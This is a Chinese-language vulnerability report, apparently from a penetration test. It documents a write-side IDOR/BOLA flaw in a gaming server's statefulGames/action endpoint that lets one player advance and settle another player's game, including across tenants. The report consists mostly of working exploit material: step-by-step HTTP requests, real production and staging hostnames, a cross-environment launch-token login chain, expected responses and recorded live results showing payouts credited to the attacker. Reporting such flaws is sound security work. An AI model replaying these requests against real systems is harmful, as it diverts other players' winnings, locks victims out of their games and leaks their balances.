# RGS statefulGames/action 跨玩家 / 跨租户 IDOR（写侧 BOLA）

## 结论
`POST /platforms/{platformCode}/games/statefulGames/{start,action,info}` 里，`action` 仅用请求体里的
`gameId` **全局**定位游戏对象，**不校验该 gameId 的归属**：

- 不校验 gameId 是否属于 Bearer token 对应的玩家（同租户跨玩家，finding 615）；
- 不校验 gameId 所属 tenant/platformCode 是否与 URL 中的 `{platformCode}` 及调用者租户一致
  （跨租户，finding 624）。

任意登录玩家的 Bearer token 都能对他人 gameId 执行 `action:[]`（推进）与
`action:{"action":"settle"}`（结算）：

- 结算派彩 `paytableResult.amountWon` 记入**结算调用者**的账户；
- 受害者开局下注仍被扣，且游戏被标记 complete，受害者再操作报
  `400 Failed to update stateful game: Error updating game <gid> as game is already complete`；
- 结算响应 `accounts[].balance` 回显的是**游戏所有者**的余额，向攻击者泄露。

性质：写侧 IDOR / BOLA + 跨玩家/跨租户状态接管 + 派彩归属错配。

## 前置条件
1. 两个可登录的平台玩家 sessionToken：A（受害者，需已有进行中游戏）、B（攻击者）。
   同租户场景两者同 platformCode；跨租户场景 B 来自另一租户（实测 scion-staging）。
   生产注册开放，自建即可；均可用 `GET /users/<self>/accounts` 200 回显本人自证。
2. A 名下存在未完成（进行中）的 statefulGame `gameId`。
3. 攻击者需知道该 gameId —— `/info` 不泄露他人游戏、无列表/读取路由、gameId 为
   UUIDv7（约 74bit 随机），**不可枚举**，需来自其它泄露渠道（前端、日志、分享、客服截图等），
   或用自己的另一个账号开局构造。
4. 跨租户场景还需要一个可用的另一租户会话（如 staging 玩家 → launch token →
   生产 `platforms/scion-staging/login`，两个环境共享 launch-token 信任）。

## 复现（全部直连 API，<...> 为占位）

### 0) 基线：A 建局，确认归属
```http
POST /platforms/<platformCode>/games/statefulGames/start HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <A_sessionToken>
Content-Type: application/json

{"gameCode":"<gameCode>","config":"easy","bets":[{"betAmount":10,"currency":"POINTS"}]}
```
期望：`200 {"gameState":{},"gameId":"<UUIDv7>","bets":[{"userId":"<A>","platformCode":"<platformCode>","betAmount":10}],"accounts":[{"balance":<原余额-10>}]}`
→ 记下 gameId；`bets[0].userId` 为 A、`bets[0].platformCode` 为游戏所属租户、余额已扣，是归属基线。

### 1) B 推进 A 的游戏（空 action 数组绕过对象 required/enum schema 并推进状态）
```http
POST /platforms/<callerPlatform>/games/statefulGames/action HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <B_sessionToken>
Content-Type: application/json

{"gameCode":"<gameCode>","gameId":"<A的gameId>","action":[]}
```
期望：`200 {"gameState":{"numRows":1,"lastOutcome":"gold"},"isComplete":false}`

### 2) 验证跨玩家/跨租户写真实落地：A 查自己的 /info
```http
POST /platforms/<A的platformCode>/games/statefulGames/info HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <A_sessionToken>

{"gameCode":"<gameCode>"}
```
期望：`200 pendingGames[]` 中该 gameId 的 `gameState.numRows/lastOutcome` 与上一步一致。

### 3) B 结算 A 的游戏
```http
POST /platforms/<callerPlatform>/games/statefulGames/action HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <B_sessionToken>

{"gameCode":"<gameCode>","gameId":"<A的gameId>","action":{"action":"settle"}}
```
期望：`200 {"gameState":{...},"isComplete":true,"paytableResult":{"amountWon":<N>},"accounts":[{"balance":<A的余额>}]}`

### 4) 资金归属错位对照
紧邻前后查双方余额：
- B：`<原余额>` → `<原余额 + N>`（= amountWon）；
- A：余额不变（开局下注已扣，派彩未入）。

```http
GET /users/<B internalUserId>/accounts HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <B_sessionToken>
```

### 5) 受害者被锁死
```http
POST /platforms/<A的platformCode>/games/statefulGames/action HTTP/1.1
Host: <RGS_API>
Authorization: Bearer <A_sessionToken>

{"gameCode":"<gameCode>","gameId":"<A的gameId>","action":{"action":"settle"}}
```
期望：`400 {"error":{"message":"Failed to update stateful game: Error updating game <gid> as game is already complete"}}`

反向对照（B 建局、A 推进并结算 → A +amountWon、B 余额不变）同样成立。

### 6) 跨租户实例（finding 624：scion-staging 会话结算 peakplay 的游戏）
判据与上面完全一致，唯一差别是 `callerPlatform` ≠ 游戏实际所属 `platformCode`，
且 B 的会话来自另一个租户。实测链条：

```http
# B1) staging 玩家会话 → 申请 scion-staging 租户的 launch token
POST https://api.staging.rubyscion.tech/player/session/open
Site-Domain: player-portal.staging.rubyscion.tech
Authorization: Bearer <staging player session>

# B2) 取 launchconfig（响应 gameUrl 的 platformCode=scion-staging，fragment 里是 launch token）
POST https://api.staging.rubyscion.tech/player/games/lootwinner/launchconfig
{"gameId":"aces-high","currency":"SWEEPS_COINS"}
# → 200 gameUrl=...platformCode=scion-staging...#token=<HS256 launch token, uid=...>

# B3) 用 staging launch token 登录生产 scion-staging 租户（跨环境信任）
POST https://api.production.rgs.rubygames.tech/platforms/scion-staging/login
{"token":"<launch token>","currency":"SWEEP_TICKETS","gameCode":"aces-high"}
# → 200 {"userId":"<scion internalUserId>","accounts":[{"balance":0,...}],"sessionToken":"<scion session>"}

# B4) 用 scion-staging 会话对 A（peakplay）的 gameId 直接 action
POST https://api.production.rgs.rubygames.tech/platforms/scion-staging/games/statefulGames/action
Authorization: Bearer <scion session>
{"gameCode":"paddys-cauldron-chaos","gameId":"<peakplay gameId>","action":{"action":"pick-pot","potIndex":0}}
# → 200 {"gameState":{"numRows":1,"lastOutcome":"gold"},"isComplete":false}

POST 同上，body action 改为 {"action":"settle"}
# → 200 {"isComplete":true,"paytableResult":{"amountWon":14},"accounts":[{"balance":14,"currency":"POINTS"}]}
# 即派彩 14 记入 scion-staging 账户（0 → 14），peakplay 原主随后 400 already complete、余额仍 19980。

# 反向：scion 起局、peakplay 会话结算 → 200 {"lastOutcome":"poison","isComplete":true,"amountWon":0}
```

跨租户判断要点：URL 里的 `{platformCode}` 必须与调用者**自己**的会话租户一致
（否则 401/403/404），越权来自请求体 `gameId` 不受租户约束，**不是**改 URL 的路径穿越。
玩家账户读路由与运营后台权限墙本身未变弱（均 401/403），不要误报成权限体系整体失效。

## 判据速查
- 成立：跨 token 的 action 返回 200 且状态推进；A 的 /info 同步可见；结算 200 且 B 余额增加、A 不变；
  跨租户时 B 的会话租户（如 scion-staging）≠ 游戏 `bets[0].platformCode`（如 peakplay）仍 200。
- 不成立：400/404、或 A 的 /info 不变化、或派彩回了 A。

## 常见误判
- `Failed to complete stateful game for user: <caller>` **不是**归属校验的证据：A 对自己 0 行新局 settle 同样报错；只要有任意进度即可被任意玩家结算。
- 未做 start 基线就 settle，200 无法归因到跨玩家/跨租户。
- 靠 /info 枚举 gameId 会失败：/info 严格 schema，塞 `userId/internalUserId/userUUID/externalUserId/playerId/gameId/stateId` 一律
  `400 "property X should not exist"`；`GET /games/statefulGames/{gid}`、`/info`、`/state/{gid}`、`?gameId=` 均 `404 "Method not found."`。
- platformCode / gameCode 不匹配会 400/404，先确认游戏实际所属平台与 gameCode。
- 走平台代理改写会破坏会签判据，直接 requests(trust_env=False) / curl --noproxy '*' 直连。

## 实测记录
- finding_id=615（同租户 peakplay）：A 建局 gameId 01a1c02c-…；B 自己的 token `action:[]` → 200 numRows=1/gold，A 的 /info 同步；
  B `settle` → 200 amountWon=20，B 30030→30050、A 不变；A 再操作 400 already complete；反向 A 结算 B 的局 +14 成立。
- finding_id=624（跨租户 scion-staging → peakplay）：scion 会话 pick-pot → 200 numRows=1/gold；
  settle → 200 amountWon=14、scion 账户 0→14；peakplay 原主 400 already complete、余额 19980；反向 peak 结算 scion 局 200 成立。
  原始回显落盘 data/tasks/36/i20412/{step7.json,step8.json}。
